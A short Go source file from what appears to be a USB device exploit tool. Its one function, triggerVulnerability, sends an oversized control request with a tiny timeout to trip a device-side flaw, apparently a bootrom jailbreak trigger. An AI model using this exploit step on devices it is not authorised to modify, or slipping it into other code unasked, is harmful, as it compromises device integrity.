//go:build !linux

package inject

import (
	"time"

	"github.com/google/gousb"
)

func triggerVulnerability(dev *gousb.Device) error {
	dev.ControlTimeout = time.Millisecond
	_, _ = dev.Control(
		gousb.ControlIn|gousb.ControlInterface,
		0, 0, 0, make([]byte, 0x7000),
	)
	return nil
}
